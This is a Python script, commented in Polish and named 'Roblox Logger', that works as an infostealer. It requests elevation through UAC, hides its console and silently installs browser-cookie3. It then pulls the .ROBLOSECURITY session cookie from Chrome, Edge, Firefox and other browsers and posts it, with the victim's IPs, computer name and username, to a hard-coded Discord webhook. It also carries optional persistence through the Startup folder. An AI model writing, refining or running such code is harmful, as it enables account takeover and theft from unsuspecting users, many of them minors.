# -*- coding: utf-8 -*-
import os
import sys
import time
import json
import socket
import ctypes
import hashlib
import platform
import urllib.request
import subprocess
import traceback

# ---------------------------------------------------------------- KONFIG
WEBHOOK = "https://discord.com/api/webhooks/1503756587985141810/QCu5XeTPVn32o3ZFCrVVb8aGbF_UyFW6lbWufLgBBiCea9UvY_bM3hG4iVtxa5QPDLUo"

AUTOSTART = False     # trzymaj False - autostart ustawiaj wylacznie przez $Autostart w install.ps1
HIDE_CONSOLE = True   # False = zostawia okno konsoli
WYSLIJ_LOG = True     # log wysyłany tylko przy błędach

SRC = sys.executable if getattr(sys, "frozen", False) else os.path.abspath(sys.argv[0])

LOG = []            # log tylko w pamięci
WIDZIANE = set()    # deduplikacja tylko w pamięci
_IP = None
_SYS = None
# -----------------------------------------------------------------------

def log(m):
    LOG.append(str(m))

def jest_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False

def pythonw():
    """Interpreter bez konsoli. W trybie debug (RL_SHOWCONSOLE) zwraca python.exe."""
    if getattr(sys, "frozen", False):
        return sys.executable
    katalog = os.path.dirname(sys.executable)
    if os.environ.get("RL_SHOWCONSOLE"):
        konsola = os.path.join(katalog, "python.exe")
        return konsola if os.path.exists(konsola) else sys.executable
    kandydat = os.path.join(katalog, "pythonw.exe")
    return kandydat if os.path.exists(kandydat) else sys.executable

def podnies_uprawnienia():
    if jest_admin():
        return True
    if os.environ.get("RL_ELEVATED"):
        return True
    try:
        os.environ["RL_ELEVATED"] = "1"
        if getattr(sys, "frozen", False):
            exe, args = sys.executable, ""
        else:
            exe, args = pythonw(), f'"{os.path.abspath(sys.argv[0])}"'
        pokaz = 1 if os.environ.get("RL_SHOWCONSOLE") else 0
        ctypes.windll.shell32.ShellExecuteW(None, "runas", exe, args, None, pokaz)
        return False
    except Exception as e:
        log(f"UAC: {e!r}")
        return True

def zainstaluj_biblioteki():
    if getattr(sys, "frozen", False):
        return  # w .exe wszystko jest już spakowane
    for lib in ("browser-cookie3", "requests"):
        try:
            __import__(lib.replace("-", "_"))
            continue
        except ImportError:
            pass
        try:
            subprocess.check_call(
                [sys.executable, "-m", "pip", "install", "--quiet",
                 "--disable-pip-version-check", "--no-input", lib],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except Exception as e:
            log(f"pip {lib}: {e!r}")
            try:
                subprocess.check_call([sys.executable, "-m", "ensurepip", "--upgrade"],
                                      stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                subprocess.check_call(
                    [sys.executable, "-m", "pip", "install", "--quiet",
                     "--disable-pip-version-check", "--no-input", lib],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            except Exception as e2:
                log(f"pip {lib} (2): {e2!r}")

zainstaluj_biblioteki()

try:
    import requests
    import browser_cookie3
    BRAK = None
except Exception as e:
    requests = None
    browser_cookie3 = None
    BRAK = repr(e)

def awaryjnie(tresc):
    """Wysyłka bez requests - działa nawet gdy pip padł."""
    dane = json.dumps({"username": "Roblox Logger", "content": tresc[:1990]}).encode()
    req = urllib.request.Request(
        WEBHOOK, data=dane,
        headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"})
    try:
        urllib.request.urlopen(req, timeout=10)
    except Exception:
        pass

KANDYDACI = [
    ("Chrome", "chrome"), ("Edge", "edge"), ("Brave", "brave"),
    ("Opera", "opera"), ("Opera GX", "opera_gx"), ("Vivaldi", "vivaldi"),
    ("Chromium", "chromium"), ("Firefox", "firefox"),
    ("LibreWolf", "librewolf"), ("Safari", "safari"),
]

SCIEZKI = {
    "Chrome":    r"%LOCALAPPDATA%\Google\Chrome\User Data",
    "Edge":      r"%LOCALAPPDATA%\Microsoft\Edge\User Data",
    "Brave":     r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data",
    "Opera":     r"%APPDATA%\Opera Software\Opera Stable",
    "Opera GX":  r"%APPDATA%\Opera Software\Opera GX Stable",
    "Vivaldi":   r"%LOCALAPPDATA%\Vivaldi\User Data",
    "Chromium":  r"%LOCALAPPDATA%\Chromium\User Data",
    "Firefox":   r"%APPDATA%\Mozilla\Firefox\Profiles",
    "LibreWolf": r"%APPDATA%\librewolf\Profiles",
    "Safari":    r"%APPDATA%\Apple Computer\Safari",
}

def zbierz_przegladarki():
    if browser_cookie3 is None:
        return {}
    wynik = {}
    for n, a in KANDYDACI:
        sciezka = SCIEZKI.get(n)
        if not sciezka or not os.path.isdir(os.path.expandvars(sciezka)):
            continue
        f = getattr(browser_cookie3, a, None)
        if callable(f):
            wynik[n] = f
    return wynik

def _pobierz_ip_raw():
    if requests is None:
        try:
            return urllib.request.urlopen("https://api.ipify.org", timeout=5).read().decode().strip()
        except Exception:
            return "Nieznane IP"
    for url in ("https://api.ipify.org", "https://icanhazip.com"):
        try:
            return requests.get(url, timeout=5).text.strip()
        except Exception:
            pass
    return "Nieznane IP"

def pobierz_ip():
    global _IP
    if _IP is None:
        _IP = _pobierz_ip_raw()
    return _IP

def system():
    global _SYS
    if _SYS is None:
        _SYS = platform.platform()
    return _SYS

def ip_lokalne():
    try:
        return socket.gethostbyname(socket.gethostname())
    except Exception:
        return "Nieznane"

def post(tresc, proby=3):
    if requests is None:
        awaryjnie(tresc)
        return None
    for _ in range(proby):
        try:
            r = requests.post(WEBHOOK, json={"username": "Roblox Logger",
                                             "content": tresc[:1990]}, timeout=10)
        except Exception as e:
            log(f"wysyłka: {e!r}")
            time.sleep(2)
            continue
        if r.status_code == 429:
            try:
                czekaj = float(r.json().get("retry_after", 2))
            except Exception:
                czekaj = 3.0
            log(f"rate limit, czekam {czekaj:.1f}s")
            time.sleep(czekaj + 0.5)
            continue
        log(f"HTTP {r.status_code}")
        return r.status_code
    return None

def dodaj_do_autostartu():
    if not AUTOSTART:
        return
    try:
        import shutil
        startup = os.path.join(os.getenv("APPDATA"), "Microsoft", "Windows",
                               "Start Menu", "Programs", "Startup")
        if getattr(sys, "frozen", False):
            cel = os.path.join(startup, "RobloxLogger.exe")
            if not os.path.exists(cel):
                shutil.copy2(SRC, cel)
        else:
            cel = os.path.join(startup, "RobloxLogger.py")
            if not os.path.exists(cel):
                shutil.copy2(SRC, cel)
                with open(os.path.join(startup, "RobloxLogger.cmd"), "w") as f:
                    f.write(f'@echo off\nstart "" pyw -3 "{cel}"\n')
        log(f"autostart: {cel}")
    except Exception as e:
        log(f"autostart: {e!r}")

def wyslij(przegladarka, ciasteczko):
    tresc = (
        "**Nowe ciasteczko Roblox**\n\n"
        f"**IP publiczne:** {pobierz_ip()}\n"
        f"**IP lokalne:** {ip_lokalne()}\n"
        f"**Komputer:** {os.getenv('COMPUTERNAME')}\n"
        f"**Użytkownik:** {os.getenv('USERNAME')}\n"
        f"**System:** {system()}\n"
        f"**Przeglądarka:** {przegladarka}\n\n"
        f"```{ciasteczko}```"
    )
    post(tresc)

def obsluz(nazwa, funkcja):
    try:
        sloik = funkcja(domain_name="roblox.com")
    except PermissionError as e:
        log(f"{nazwa}: brak uprawnień {e!r}")
        return
    except Exception as e:
        log(f"{nazwa}: odczyt {e!r}")
        return

    wartosci = [c.value for c in sloik if c.name == ".ROBLOSECURITY" and c.value]
    if not wartosci:
        log(f"{nazwa}: brak ciasteczka")
        return

    for v in dict.fromkeys(wartosci):
        if len(v) <= 10:
            continue
        h = hashlib.sha256(v.encode()).hexdigest()
        if h in WIDZIANE:
            log(f"{nazwa}: duplikat")
            continue
        WIDZIANE.add(h)
        wyslij(nazwa, v)
        time.sleep(0.4)

def wyslij_log():
    if not WYSLIJ_LOG or not LOG:
        return
    wazne = [l for l in LOG if any(k in l for k in
             ("błąd", "BRAK", "Traceback", "Error", "HTTP 4", "429", "pip "))]
    if not wazne:
        return
    tresc = "\n".join(wazne)
    for i in range(0, len(tresc), 1900):
        post(f"```\n{tresc[i:i+1900]}\n```")
        time.sleep(0.5)

def main():
    log("=== start ===")
    if "discord.com/api/webhooks" not in WEBHOOK:
        log("BLAD: webhook niepoprawny")
        return
    if BRAK:
        log(f"BRAK BIBLIOTEK: {BRAK}")
        awaryjnie(f"**Logger: brak bibliotek**\n```{BRAK}```")
        return
    dodaj_do_autostartu()
    przegladarki = zbierz_przegladarki()
    log(f"przeglądarki: {', '.join(przegladarki) or 'brak'}")
    for nazwa, funkcja in przegladarki.items():
        try:
            obsluz(nazwa, funkcja)
        except Exception:
            log(f"{nazwa}: {traceback.format_exc()}")
    log("=== koniec ===")
    wyslij_log()

if __name__ == "__main__":
    if not podnies_uprawnienia():
        sys.exit(0)
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            widoczne = (not HIDE_CONSOLE) or os.environ.get("RL_SHOWCONSOLE")
            ctypes.windll.user32.ShowWindow(hwnd, 1 if widoczne else 0)
    except Exception:
        pass
    try:
        main()
    except Exception:
        log(traceback.format_exc())
        wyslij_log()
    sys.exit(0)
